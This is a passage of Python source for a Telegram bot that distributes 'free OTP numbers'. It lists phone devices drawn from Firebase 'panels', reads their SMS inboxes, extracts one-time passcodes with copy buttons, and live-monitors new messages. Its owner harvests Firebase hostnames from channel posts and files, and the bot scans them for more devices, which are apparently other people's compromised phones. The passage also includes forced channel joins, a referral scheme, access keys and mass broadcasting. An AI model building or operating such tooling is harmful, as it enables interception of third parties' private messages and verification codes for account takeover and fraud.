        rows = [
            [B("Copy Number", copy=d["number"], icon="phone2")],
            [B("SMS Inbox", "sms:%d:0" % idx, icon="chat"),
             B("Live Monitor", "mon:%d" % idx, icon="eyes2")],
            [B("Regenerate", "gen", icon="sync"), B("Home", "home", icon="king")],
            [B("Open Mini App", webapp=app_link(uid), icon="launch")],
        ]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    def device_card(self, d: dict, title: str) -> str:
        status = ("%s <b>ONLINE</b>" % pe("green", "\U0001f7e2")) if d["online"] else \
                 ("%s <b>OFFLINE</b>" % pe("red", "\u26aa"))
        batt = ("%d%%" % d["battery"]) if d["battery"] else "\u2014"
        gauge = bar((d["battery"] or 0) / 100.0, 8)
        return (
            "%s <b>%s</b>\n"
            "%s\n"
            "<blockquote>"
            "%s <code>%s</code>\n"
            "%s\n"
            "%s %s\n"
            "%s %s\n"
            "%s %s %s\n"
            "%s %s\n"
            "</blockquote>"
        ) % (
            pe("mobile", "\U0001f4f1"), title, RULE,
            pe("phone2", "\U0001f4f2"), d["number"] or "no number",
            status,
            pe("dev", "\U0001f4bb"), d["model"],
            pe("sim", "\U0001f4f6"), d["network"],
            pe("plug", "\U0001f50c"), batt, gauge,
            pe("folder", "\U0001f4c1"), d["panel"],
        )

    def stash(self, uid: int, dev_id: str) -> int:
        bucket = self.maps.setdefault(uid, [])
        if dev_id in bucket:
            return bucket.index(dev_id)
        bucket.append(dev_id)
        if len(bucket) > 120:
            del bucket[:40]
        return len(bucket) - 1

    def dev_of(self, uid: int, idx: int):
        bucket = self.maps.get(uid) or []
        if 0 <= idx < len(bucket):
            return _cache["devices"].get(bucket[idx])
        return None

    async def pool(self, chat_id, uid, page=0, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        devices = [d for d in _cache["devices"].values() if d["number"]]
        devices.sort(key=lambda d: (not d["online"], not d["number"], -d["battery"]))
        per = 6
        pages = max(1, (len(devices) + per - 1) // per)
        page = max(0, min(page, pages - 1))
        chunk = devices[page * per:(page + 1) * per]
        rows = []
        for d in chunk:
            idx = self.stash(uid, d["id"])
            rows.append([B("%s \u00b7 %s" % (d["number"], d["panel"][:12]),
                           "dv:%d" % idx,
                           icon="green" if d["online"] else "red")])
        nav = []
        if page > 0:
            nav.append(B("Prev", "pl:%d" % (page - 1), icon="prev"))
        nav.append(B("%d / %d" % (page + 1, pages), "noop", icon="dir"))
        if page < pages - 1:
            nav.append(B("Next", "pl:%d" % (page + 1), icon="next"))
        rows.append(nav)
        rows.append([B("Generate", "gen", icon="bolt"), B("Home", "home", icon="king")])
        rows.append([B("Open Mini App", webapp=app_link(uid), icon="launch")])
        text = ("%s <b>NUMBER POOL</b>\n"
                "<blockquote>%s numbers \u00b7 page %d of %d</blockquote>") % (
            pe("dir", "\U0001f52e"), f"{len(devices):,}", page + 1, pages)
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def device_view(self, chat_id, uid, idx, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        d = self.dev_of(uid, idx)
        if not d:
            return await self.send(chat_id, "%s Device cache expired, open the pool again."
                                   % pe("alert", "\u2757"),
                                   [[B("Number Pool", "pl:0", icon="dir")]])
        rows = [[B("Copy Number", copy=d["number"] or d["cid"], icon="phone2")],
                [B("SMS Inbox", "sms:%d:0" % idx, icon="chat"),
                 B("Live Monitor", "mon:%d" % idx, icon="eyes2")],
                [B("Open Mini App", webapp=app_link(uid), icon="launch")],
                [B("Back", "pl:0", icon="top")]]
        return await self.edit(chat_id, edit_id, self.device_card(d, "DEVICE"), rows) \
            if edit_id else await self.send(chat_id, self.device_card(d, "DEVICE"), rows)

    async def sms_view(self, chat_id, uid, idx, page=0, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        d = self.dev_of(uid, idx)
        if not d:
            return await self.send(chat_id, "%s Device cache expired." % pe("alert", "\u2757"),
                                   [[B("Number Pool", "pl:0", icon="dir")]])
        url = node_url(d["node"])
        if not url:
            return await self.send(chat_id, "%s Panel is offline." % pe("alert", "\u2757"),
                                   [[B("Back", "dv:%d" % idx)]])
        msgs = await fetch_sms(url, d["cid"], SMS_LIMIT)
        if not msgs:
            return await self.send(
                chat_id,
                "%s <b>INBOX EMPTY</b>\n\n<blockquote>No SMS on this device yet.\n"
                "Number <code>%s</code></blockquote>" % (pe("chat", "\U0001f4ac"), d["number"]),
                [[B("Live Monitor", "mon:%d" % idx), B("Reload", "sms:%d:0" % idx)],
                 [B("Back", "dv:%d" % idx)]])
        per_page = 5
        pages = max(1, (len(msgs) + per_page - 1) // per_page)
        page = max(0, min(page, pages - 1))
        chunk = msgs[page * per_page:(page + 1) * per_page]
        body = []
        for m in chunk:
            snippet = m["body"][:120].replace("\n", " ")
            body.append("<b>%s</b> \u00b7 <code>%s</code>\n%s" % (
                m["sender"][:22], m["otp"] or "\u2014",
                snippet if snippet else "(empty)"))
        text = ("%s <b>INBOX</b> \u00b7 <code>%s</code>\n"
                "<blockquote expandable>%s</blockquote>\n"
                "<i>%d messages \u00b7 page %d/%d</i>") % (
            pe("chat", "\U0001f4ac"), d["number"] or d["cid"],
            "\n\n".join(body), len(msgs), page + 1, pages)
        rows = []
        otps = [m for m in chunk if m["otp"]]
        for m in otps[:4]:
            rows.append([B("Copy OTP %s" % m["otp"], copy=m["otp"], icon="key2")])
        if chunk:
            rows.append([B("Copy SMS", copy=chunk[0]["body"][:200], icon="chat")])
        nav = []
        if page > 0:
            nav.append(B("Prev", "sms:%d:%d" % (idx, page - 1), icon="prev"))
        nav.append(B("%d/%d" % (page + 1, pages), "sms:%d:%d" % (idx, page), icon="dir"))
        if page < pages - 1:
            nav.append(B("Next", "sms:%d:%d" % (idx, page + 1), icon="next"))
        rows.append(nav)
        rows.append([B("Copy Number", copy=d["number"] or d["cid"], icon="phone2"),
                     B("Monitor", "mon:%d" % idx, icon="eyes2")])
        rows.append([B("Back", "dv:%d" % idx, icon="top")])
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def sms_hub(self, chat_id, uid, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        devices = [d for d in _cache["devices"].values() if d["number"]]
        devices.sort(key=lambda d: (not d["online"], -int(d["battery"] or 0)))
        rows = []
        for d in devices[:8]:
            idx = self.stash(uid, d["id"])
            rows.append([B("%s \u00b7 %s" % (d["number"], d["panel"][:12]),
                           "sms:%d:0" % idx,
                           icon="green" if d["online"] else "red")])
        if not devices:
            rows.append([B("Generate a number first", "gen", icon="bolt")])
        rows.append([B("Generate", "gen", icon="bolt"), B("Home", "home", icon="king")])
        rows.append([B("Open Mini App", webapp=app_link(uid), icon="launch")])
        text = ("%s <b>LIVE SMS</b>\n"
                "<blockquote>Pick a device to read its inbox.\n"
                "Every OTP gets a one-tap copy button.</blockquote>") % pe("chat", "\U0001f4ac")
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def monitor(self, chat_id, uid, idx, edit_id=None):
        state = self.access(uid)
        if not state["valid"]:
            return await self.expired(chat_id, uid, edit_id)
        d = self.dev_of(uid, idx)
        if not d:
            return await self.send(chat_id, "%s Device cache expired." % pe("alert", "\u2757"),
                                   [[B("Number Pool", "pl:0", icon="dir")]])
        self.monitors.pop(uid, None)
        text = ("%s <b>LIVE MONITOR ARMED</b>\n\n"
                "<blockquote>Device <code>%s</code>\n"
                "New SMS arrives here automatically, with a copy button attached."
                "</blockquote>") % (pe("eyes2", "\U0001f440"), d["number"] or d["cid"])
        rows = [[B("Stop Monitor", "stopmon", icon="alert"),
                 B("Inbox", "sms:%d:0" % idx, icon="speech")],
                [B("Home", "home", icon="king")]]
        if edit_id:
            await self.edit(chat_id, edit_id, text, rows)
        else:
            await self.send(chat_id, text, rows)
        task = asyncio.create_task(self._monitor_loop(chat_id, uid, d))
        self.monitors[uid] = task

    async def _monitor_loop(self, chat_id, uid, d):
        seen = set()
        first = True
        try:
            while uid in self.monitors and access_state(uid)["valid"]:
                url = node_url(d["node"])
                if not url:
                    await asyncio.sleep(10)
                    continue
                msgs = await fetch_sms(url, d["cid"], 10)
                if first:
                    seen = {m["id"] for m in msgs[:3]}
                    first = False
                fresh = [m for m in msgs if m["id"] not in seen]
                for m in reversed(fresh[:3]):
                    seen.add(m["id"])
                    body = ("%s <b>NEW SMS</b> \u00b7 <code>%s</code>\n\n"
                            "<blockquote><b>%s</b>\n%s</blockquote>") % (
                        pe("bolt", "\u26a1"), d["number"] or d["cid"],
                        m["sender"], m["body"][:300] or "(empty)")
                    rows = []
                    if m["otp"]:
                        rows.append([B("Copy OTP %s" % m["otp"], copy=m["otp"])])
                    rows.append([B("Copy SMS", copy=m["body"][:200])])
                    await self.send(chat_id, body, rows)
                await asyncio.sleep(8)
        except asyncio.CancelledError:
            pass
        except Exception as exc:
            log("monitor stopped: %s" % exc)

    async def account(self, chat_id, uid, edit_id=None):
        state = access_state(uid)
        urec = get_user(uid)
        key = current_key(uid) if state["valid"] else ""
        pct = (state["remaining"] / (int(FREE_HOURS) * 3600.0)) if state["valid"] else 0.0
        text = (
            "%s <b>MY ACCESS</b>\n"
            "%s\n"
            "<blockquote>"
            "%s <b>Plan</b>     <b>%s hours free</b>\n"
            "%s <b>Left</b>     <b>%s</b>\n"
            "%s <b>Invites</b>  <b>%d</b>\n"
            "</blockquote>\n"
            "%s\n"
            "%s <code>%s</code>"
        ) % (pe("shield", "\U0001f6e1"), RULE,
             pe("diamond", "\U0001f48e"), int(FREE_HOURS),
             pe("hour", "\u23f3"),
             fmt_remaining(state["remaining"]) if state["valid"] else "expired",
             pe("person", "\U0001f464"), len(urec.get("refs") or []),
             bar(pct),
             pe("key", "\U0001f511"), key or "\u2014")
        rows = [[B("Open Mini App", webapp=app_link(uid), icon="launch")]] if state["valid"] else []
        if key:
            rows.append([B("Copy Key", copy=key, icon="key2")])
        rows.append([B("Invite & Earn", "ref", icon="giftbox")])
        rows.append([B("Home", "home", icon="king")])
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)
    async def referral(self, chat_id, uid, edit_id=None):
        urec = get_user(uid)
        count = len(urec.get("refs") or [])
        text = (
            "%s <b>INVITE &amp; EARN ACCESS</b>\n"
            "%s\n"
            "<blockquote>%s Friend joins with your link \u2192 <b>+%d minutes</b>\n"
            "%s Closed window? It re-opens for a full <b>%d hours</b>.</blockquote>\n"
            "%s\n"
            "%s <code>%s</code>\n"
            "%s <b>%d</b> friends joined"
        ) % (pe("gift", "\U0001f381"), RULE,
             pe("spark", "\u2728"), REF_BONUS_MINUTES,
             pe("zap", "\u26a1"), int(FREE_HOURS),
             RULE,
             pe("link", "\U0001f517"), ref_link(uid),
             pe("person", "\U0001f464"), count)
        share = ("https://t.me/share/url?url=%s&text=%s" %
                 (ref_link(uid), "Free OTP numbers"))
        rows = [[B("Copy Link", copy=ref_link(uid), icon="link")],
                [B("Share", url=share, icon="mega")],
                [B("Open Mini App", webapp=app_link(uid), icon="launch")],
                [B("Home", "home", icon="king")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)
    async def help_screen(self, chat_id, uid, edit_id=None):
        text = (
            "%s <b>COMMANDS</b>\n\n"
            "<blockquote>/start \u2014 main menu\n"
            "/app \u2014 open the mini app\n"
            "/mykey \u2014 show your access key\n"
            "/stats \u2014 live pool stats\n"
            "/help \u2014 this list</blockquote>"
        ) % pe("brain", "\U0001f9e0")
        rows = [[B("Home", "home", icon="king")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    # ------------------------------------------------------------ admin
    async def admin(self, chat_id, uid, edit_id=None):
        """Entry point. The full console lives in admin_ext (28 buttons)."""
        if not self.panel.is_admin(uid):
            return
        return await self.panel.home(chat_id, uid, edit_id)

    async def admin_legacy(self, chat_id, uid, edit_id=None):
        if not is_owner(uid):
            return
        devices = _cache["devices"]
        users = load_users()
        active = sum(1 for u in users.values() if access_state(int(u.get("uid") or 0))["valid"])
        text = (
            "%s <b>ADMIN CONSOLE</b>\n\n"
            "<blockquote>"
            "nodes     <b>%d</b> / %d\n"
            "devices   <b>%d</b>\n"
            "online    <b>%d</b>\n"
            "users     <b>%d</b>  (active %d)\n"
            "scan      <b>%s</b>  (%ss)\n"
            "</blockquote>"
        ) % (pe("tools", "\U0001f6e0"), len(load_nodes()), MAX_NODES,
             len(devices), sum(1 for d in devices.values() if d["online"]),
             len(users), active, _cache["scanned_at"] or "\u2014",
             _cache.get("cost", 0))
        rows = [[B("Rescan Now", "adm:scan", icon="sync"),
                 B("Broadcast", "adm:bc", icon="mega")],
                [B("Firebase Manager", "fb", icon="folder", tone="danger"),
                 B("Mini App Sync", "fb:sync", icon="sync",
                   tone="success")],
                [B("Custom Key", "adm:key", icon="key"),
                 B("Key List", "adm:keylist", icon="dir")],
                [B("Add Nodes", "adm:add", icon="folder"),
                 B("Node List", "adm:nodes:0", icon="dir")],
                [B("Home", "home", icon="king")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def admin_nodes(self, chat_id, uid, page=0, edit_id=None):
        if not is_owner(uid):
            return
        nodes = load_nodes()
        per = 8
        pages = max(1, (len(nodes) + per - 1) // per)
        page = max(0, min(page, pages - 1))
        rows = []
        for i, n in enumerate(nodes[page * per:(page + 1) * per]):
            rows.append([B("%s \u00b7 %d dev" % (node_label(n)[:20],
                                                 _cache["nodes"].get(n, 0)),
                           "noop", icon="folder"),
                         B("Remove", "adm:del:%d" % (page * per + i), icon="cross")])
        nav = []
        if page > 0:
            nav.append(B("Prev", "adm:nodes:%d" % (page - 1), icon="prev"))
        nav.append(B("%d / %d" % (page + 1, pages), "noop", icon="dir"))
        if page < pages - 1:
            nav.append(B("Next", "adm:nodes:%d" % (page + 1), icon="next"))
        rows.append(nav)
        rows.append([B("Back", "adm", icon="top")])
        text = "%s <b>PANELS</b> \u00b7 %d nodes" % (pe("dir", "\U0001f52e"), len(nodes))
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def admin_keys(self, chat_id, uid, edit_id=None):
        """Duration picker for a hand-made key."""
        if not is_owner(uid):
            return
        plans = [(3, "3 Hours"), (6, "6 Hours"), (12, "12 Hours"),
                 (24, "1 Day"), (72, "3 Days"), (168, "7 Days"),
                 (720, "30 Days"), (8760, "1 Year")]
        rows = []
        for i in range(0, len(plans), 2):
            pair = plans[i:i + 2]
            rows.append([B(lbl, "adm:key:%d" % h, icon="hour") for h, lbl in pair])
        rows.append([B("Key List", "adm:keylist", icon="dir"),
                     B("Admin", "adm", icon="gear")])
        total = len([r for r in load_keys().values() if r.get("kind") == "custom"])
        text = (
            "%s <b>CUSTOM KEY GENERATOR</b>\n\n"
            "<blockquote>Pick a duration. The key is minted instantly and works "
            "in the <b>mini app</b> login box.\n\n"
            "timer starts on first login\n"
            "device locks on first login\n"
            "no 3 hour cap</blockquote>\n\n"
            "%s custom keys made so far: <b>%d</b>"
        ) % (pe("key", "\U0001f511"), pe("dir", "\U0001f52e"), total)
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def admin_key_new(self, chat_id, uid, hours, edit_id=None):
        if not is_owner(uid):
            return
        rec = make_custom_key(hours)
        key = rec["key"]
        text = (
            "%s <b>CUSTOM KEY CREATED</b>\n\n"
            "<blockquote>key       <code>%s</code>\n"
            "duration  <b>%s</b>\n"
            "status    <b>unused</b>\n"
            "device    <i>binds on first login</i></blockquote>\n\n"
            "%s Paste this key in the <b>mini app</b> login box \u2014 it opens "
            "exactly <b>%s</b> of access."
        ) % (pe("key", "\U0001f511"), key, fmt_hours(hours),
             pe("launch", "\U0001f680"), fmt_hours(hours))
        rows = [[B("Copy Key", copy=key, icon="key2")],
                [B("Another %s" % fmt_hours(hours), "adm:key:%d" % int(hours),
                   icon="sync")],
                [B("Key List", "adm:keylist", icon="dir"),
                 B("Admin", "adm", icon="gear")]]
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def admin_key_list(self, chat_id, uid, edit_id=None):
        if not is_owner(uid):
            return
        recs = custom_keys(8)
        rows = []
        for r in recs:
            st = key_status(r)
            mark = {"unused": "yellow", "active": "green",
                    "expired": "red", "revoked": "red"}[st]
            rows.append([
                B("%s \u00b7 %s" % (r["key"], fmt_hours(r.get("hours") or 0)),
                  "noop", icon=mark),
                B("Revoke", "adm:rev:%s" % r["key"], icon="cross"),
            ])
        if not recs:
            rows.append([B("No keys yet \u2014 make one", "adm:key", icon="key")])
        rows.append([B("New Key", "adm:key", icon="key"),
                     B("Admin", "adm", icon="gear")])
        text = (
            "%s <b>CUSTOM KEYS</b>\n\n"
            "<blockquote>%s unused   %s active   %s expired   %s revoked</blockquote>"
        ) % (pe("dir", "\U0001f52e"),
             pe("yellow", "\U0001f7e1"),
             pe("green", "\U0001f7e2"),
             pe("red", "\U0001f534"),
             pe("cross", "\u274c"))
        if edit_id:
            return await self.edit(chat_id, edit_id, text, rows)
        return await self.send(chat_id, text, rows)

    async def broadcast(self, uid, text):
        users = load_users()
        sent = failed = 0
        for k in list(users.keys()):
            res = await self.send(int(k), text)
            if res.get("ok"):
                sent += 1
            else:
                failed += 1
            await asyncio.sleep(0.05)
        return sent, failed

    async def broadcast_copy(self, src_chat, message_id):
        """Copy the owner's message verbatim to every user.

        copyMessage keeps premium/custom emoji, entities, HTML, photos,
        videos, files and inline buttons with their real callbacks -- the
        recipient sees exactly what the owner sent. Runs as a background
        task so the bot never freezes while a big list is being served.
        """
        users = list(load_users().keys())
        sent = failed = 0
        try:
            for k in users:
                ok = False
                for attempt in range(3):
                    res = await tg("copyMessage", chat_id=int(k),
                                   from_chat_id=src_chat,
                                   message_id=message_id)
                    if res.get("ok"):
                        ok = True
                        break
                    desc = str(res.get("description") or "")
                    if "retry after" in desc.lower():
                        wait = 2.0
                        try:
                            wait = float(res.get("parameters", {})
                                         .get("retry_after", 2))
                        except Exception:                      # noqa: BLE001
                            pass
                        await asyncio.sleep(min(wait, 10) + 0.2)
                        continue
                    if "too many requests" in desc.lower():
                        await asyncio.sleep(2.0)
                        continue
                    break
                if ok:
                    sent += 1
                else:
                    failed += 1
                await asyncio.sleep(0.035)
        except Exception as exc:                               # noqa: BLE001
            log("broadcast copy failed: %s" % str(exc)[:160])
        try:
            await self.send(
                src_chat,
                "%s <b>BROADCAST DONE</b>\n\n<blockquote>sent %d\nfailed %d"
                "</blockquote>" % (pe("mega", "\U0001f4e3"), sent, failed),
                [[B("Admin", "adm", icon="gear")]])
        except Exception:                                      # noqa: BLE001
            pass
        return sent, failed

    # ------------------------------------------------------------ dispatch
    async def handle_update(self, u: dict):
        try:
            if "callback_query" in u:
                return await self.on_callback(u["callback_query"])
            # ---- Telegram Stars: confirm the pre-checkout instantly
            if "pre_checkout_query" in u:
                pcq = u["pre_checkout_query"]
                return await tg("answerPreCheckoutQuery",
                                pre_checkout_query_id=pcq.get("id"), ok=True)
            # ---- a join request counts as joined for private channels
            if "chat_join_request" in u:
                jr = u["chat_join_request"]
                try:
                    _ch = jr.get("chat") or {}
                    _uid = int((jr.get("from") or {}).get("id") or 0)
                    self.panel.otp.mark_join_req(str(_ch.get("id")), _uid)
                    # a channel saved as @username must match the numeric id
                    # Telegram reports in the request
                    if _ch.get("username"):
                        self.panel.otp.mark_join_req("@" + _ch["username"], _uid)
                except Exception as exc:
                    log("join req: %s" % exc)
                return None
            if "channel_post" in u:
                return await self.on_channel_post(u["channel_post"])
            msg = u.get("message") or u.get("edited_message")
            if msg:
                if msg.get("successful_payment"):
                    return await self.paid(msg)
                return await self.on_message(msg)
        except Exception as exc:
            log("update error: %s" % exc)

    async def on_channel_post(self, post: dict):
        """Harvest Firebase panels from every post in a channel the bot runs in.

        The bot is admin in the owner's feed channel, so each new post arrives
        here: any firebase hostname in the text/caption is taken, and a .txt /
        .json / .html attachment is downloaded and mined too.  New panels are
        published to the Mini App immediately, no manual step.
        """
        try:
            text = post.get("text") or post.get("caption") or ""
            found = extract_nodes(text)
            doc = post.get("document") or {}
            fid = doc.get("file_id")
            name = str(doc.get("file_name") or "").lower()
            if fid and (not name or name.endswith(
                    (".txt", ".json", ".html", ".htm", ".csv", ".md", ".log"))):
                raw = await self._fetch_doc(fid)
                if raw:
                    found += extract_nodes(raw.decode("utf-8", "ignore"))
            found = list(dict.fromkeys([u for u in found if u]))
            if not found:
                return None
            added, total = add_nodes(found)
            log("channel import: found %d 路 new %d 路 total %d" % (len(found), added, total))
            if added:
                threading.Thread(target=merge_nodes_now, args=(found,),
                                 daemon=True).start()
            return None
        except Exception as exc:
            log("channel import failed: %s" % str(exc)[:120])
            return None

    async def _fetch_doc(self, fid: str):
        """Download a small channel attachment (<= 12 MB) into memory."""
        try:
            info = await tg("getFile", file_id=fid)
            if not info.get("ok"):
                return None
            fpath = (info.get("result") or {}).get("file_path") or ""
            if not fpath:
                return None
            url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, fpath)
            sess = await http()
            async with sess.get(url, proxy=outbound_proxy(),
                                timeout=aiohttp.ClientTimeout(total=120)) as resp:
                if resp.status != 200:
                    return None
                chunks = []
                size = 0
                while True:
                    chunk = await resp.content.read(262144)
                    if not chunk:
                        break
                    size += len(chunk)
                    if size > 12 * 1024 * 1024:
                        return b"".join(chunks)[:12 * 1024 * 1024]
                    chunks.append(chunk)
                return b"".join(chunks)
        except Exception as exc:
            log("channel doc fetch: %s" % str(exc)[:100])
            return None

    async def on_message(self, msg: dict):
        chat = msg.get("chat") or {}
        chat_id = chat.get("id")
        frm = msg.get("from") or {}
        uid = frm.get("id") or 0
        text = (msg.get("text") or "").strip()

        # ---- DM ONLY.  The bot never answers inside groups / supergroups /
        # channels: it stays silent there (no reply, no gate screen, no spam)
        # and only serves private chats.  Admin chat-id settings, backups and
        # join-request handling are untouched -- those are outbound or they
        # arrive as their own update types.
        if str(chat.get("type") or "private") != "private":
            return

        # ---- the owner's own message is remembered raw: the broadcaster needs
        # the original message id so it can deliver a byte-identical copy
        # (premium/custom emoji, HTML, media, inline buttons) instead of
        # re-rendering text and losing the formatting.
        try:
            if uid and is_owner(uid) and getattr(self.panel, "otp", None):
                self.panel.otp.last_msg[uid] = msg
        except Exception as exc:                      # noqa: BLE001
            log("last_msg: %s" % str(exc)[:80])

        # Admin is on the "Add Channel" screen and forwarded a channel post:
        # take the real chat id from it (the only reliable way for a private
        # channel whose invite link is all the admin has).
        try:
            waiting = getattr(self.panel.otp, "wait", {}).get(uid, ("",))[0]
            if waiting == "o_chadd" and not text:
                src = (msg.get("forward_from_chat") or
                       ((msg.get("forward_origin") or {}).get("chat")) or {})
                sid = src.get("id") if isinstance(src, dict) else None
                if sid:
                    text = "%s | %s" % (sid, (src.get("title") or "")[:40])
        except Exception:                           # noqa: BLE001
            pass

        if uid and not get_user(uid):
            upsert_user(uid, username=frm.get("username") or "",
                        first_name=frm.get("first_name") or "")

        if text.startswith("/rich") and getattr(self, "rich", None):
            return await self.rich.command(chat_id, uid, text)

        if text == "/id":
            return await self.send(chat_id, "ID <code>%s</code>" % uid)

        # ---- Firebase manager (owner + authorized staff only)
        if text.split("@")[0] in ("/firebase", "/fb"):
            return await self.fb_home(chat_id, uid)
        if self.fb_wait.get(uid) and not text.startswith("/"):
            if await self.fb_catch(uid, chat_id, text):
                return

        # referral deep link
        if text.startswith("/start"):
            payload = text[6:].strip()
            if payload.startswith("ref_"):
                self.apply_referral(uid, payload[4:])
            # ---- force join: channel + group, verified with getChatMember.
            # Cached (FORCE_JOIN_TTL / FORCE_JOIN_RECHECK) -- forcing a live
            # check on every /start cost two extra round trips per press and
            # was a big part of the "slow" feeling.  The Check Membership
            # button still forces a fresh check.
            if await self.gate(chat_id, uid):
                return
            # ---- force join: nothing opens until every channel is joined
            if await self.panel.otp.gate(chat_id, uid):
                return
            # if the invitee is already inside every channel, pay out now
            try:
                if await self.panel.otp.channels_ok(uid):
                    self.confirm_referral(uid)
            except Exception as exc:
                log("confirm_referral(start): %s" % exc)
            if not get_user(uid).get("key"):
                rec = issue_key(uid, frm.get("username") or "")
                upsert_user(uid, key=rec["key"])
            res = await self.home(chat_id, uid, name=frm.get("first_name") or "")
            # the reply keyboard removal is two extra API calls on a fresh
            # chat -- fire and forget so /start paints immediately
            asyncio.create_task(self.clear_kb(chat_id, uid))
            return res

        # ---- silence policy -------------------------------------------------
        # The bot answers ONLY: slash commands, the persistent keyboard
        # labels, an active multi-step input state (wait), or the owner's own
        # admin inputs (broadcast compose, node paste, backup restore).
        # Everything else is ignored completely: no reply, no home screen.
        try:
            _otp = getattr(self.panel, "otp", None)
            _wait = (getattr(_otp, "wait", {}) or {}).get(uid)
        except Exception:                                    # noqa: BLE001
            _wait = None
        _low = text.lower()
        _kb = _low.startswith(("open box", "open mini", "my key", "invite",
                               "referral", "live stats", "stats", "support",
                               "help"))
        _owner_in = bool(is_owner(uid)) and (
            bool(self.state.get(uid))
            or "firebaseio.com" in text
            or "firebasedatabase.app" in text
            or bool(msg.get("document"))
            or bool(msg.get("video") or msg.get("photo")
                    or msg.get("animation")))
        if not (text.startswith("/") or _kb or _wait or _owner_in):
            return

        # ---- every other message passes the same gate: no channel, no service
        if await self.gate(chat_id, uid):
            return
        if await self.panel.otp.gate(chat_id, uid):
            return

        # ---- broadcast: copy the owner's exact message (media, premium emoji,
        # HTML, inline buttons) to every user, in the background, so the bot
        # keeps answering while it runs.
        if is_owner(uid) and self.state.get(uid) == "bc":
            self.state.pop(uid, None)
            asyncio.create_task(
                self.broadcast_copy(chat_id, msg.get("message_id")))
            return await self.send(
                chat_id,
                "%s <b>BROADCAST STARTED</b>\n\n<blockquote>Sending your exact "
                "message to every user (formatting, emoji, buttons and media "
                "kept as-is).\n\nYou get a report here when it finishes."
                "</blockquote>" % pe("mega", "\U0001f4e3"),
                [[B("Admin", "adm", icon="gear")]])

        # ---- persistent keyboard labels (bottom-of-chat buttons)
        kbl = text.lower()
        if kbl.startswith(("open box", "open mini")):
            state = self.access(uid)
            if not state["valid"]:
                return await self.expired(chat_id, uid)
            return await self.miniapp_only(chat_id, uid)
        if kbl.startswith("my key"):
            return await self.account(chat_id, uid)
        if kbl.startswith(("invite", "referral")):
            return await self.referral(chat_id, uid)
        if kbl.startswith(("live stats", "stats")):
            return await self.send(
                chat_id,
                "%s <b>LIVE STATS</b>\n\n<blockquote>%s</blockquote>" % (
                    pe("stats2", "\U0001f4ca"), self.fleet_text()),
                [[B("Open Mini App", webapp=app_link(uid), icon="launch")],
                 [B("Home", "home", icon="king")]])
        if kbl.startswith(("support", "help")):
            if getattr(self.panel, "otp", None):
                return await self.panel.otp.user_ticket(chat_id, uid, None)
            return await self.help_screen(chat_id, uid)


        if await self.panel.catch_media(uid, chat_id, msg):
            return

        # an owner dropping a snapshot back on the bot restores the database
        if msg.get("document") and is_owner(uid):
            if await self.restore_backup(chat_id, uid, msg.get("document")):
                return
            # ...or a text/json export full of panel urls (e.g. from a channel)
            if await self.ingest_doc(chat_id, uid, msg.get("document")):
                return

        if await self.panel.catch_text(uid, chat_id, text):
            return

        if is_owner(uid) and uid in self.state:
            mode = self.state.pop(uid)
            if mode == "add":
                found = extract_nodes(text)
                added, total = add_nodes(found)
                await self.send(chat_id, "%s <b>NODES ADDED</b>\n\n<blockquote>found %d\n"
                                         "new %d\ntotal %d</blockquote>"
                                % (pe("folder", "\U0001f4c1"), len(found), added, total),
                                [[B("Rescan", "adm:scan", icon="sync"), B("Admin", "adm", icon="gear")]])
                return
            if mode == "bc":
                sent, failed = await self.broadcast(uid, text)
                await self.send(chat_id, "%s <b>BROADCAST DONE</b>\n\n<blockquote>sent %d\n"
                                         "failed %d</blockquote>"
                                % (pe("mega", "\U0001f4e3"), sent, failed),
                                [[B("Admin", "adm", icon="gear")]])
                return

        # ---- owner pastes / forwards any post that carries firebase urls:
        # add them all at once, publish the new list and scan the new panels
        # right away, so the mini app sees them on its next poll.
        if is_owner(uid) and ("firebaseio.com" in text
                              or "firebasedatabase.app" in text):
            found = extract_nodes(text)
            if found:
                added, total = add_nodes(found)
                await self.send(
                    chat_id,
                    "%s <b>NODES ADDED</b>\n\n<blockquote>found %d\nnew %d\n"
                    "total %d\n\n<i>Scanning the new panels now \u2014 they "
                    "appear in the mini app within seconds.</i></blockquote>"
                    % (pe("folder", "\U0001f4c1"), len(found), added, total),
                    [[B("Node Health", "adm:on", icon="dir"),
                      B("Admin", "adm", icon="gear")]])
                threading.Thread(target=merge_nodes_now, args=(found,),
                                 daemon=True).start()
                return

        if text.startswith("/ui") and is_owner(uid):
            arg = text[3:].strip().lower()
            if arg in ("on", "off"):
                PREMIUM["text"] = PREMIUM["icons"] = (arg == "on")
            return await self.send(
                chat_id,
                "%s <b>PREMIUM UI</b>\n%s\n<blockquote>emoji text   <b>%s</b>\n"
                "button icons <b>%s</b>\nvalidated    <b>%d</b> ids</blockquote>"
                % (pe("gear", "\u2699"), RULE, PREMIUM["text"], PREMIUM["icons"],
                   len(EMOJI_OK)),
                [[B("Home", "home", icon="king")]])
        if text in ("/keyboard", "/kb", "/menu"):
            await self.clear_kb(chat_id, uid, force=True)
            return await self.home(chat_id, uid, name=(get_user(uid).get("first_name") or ""))
        if text in ("/app", "/webapp", "/mini"):
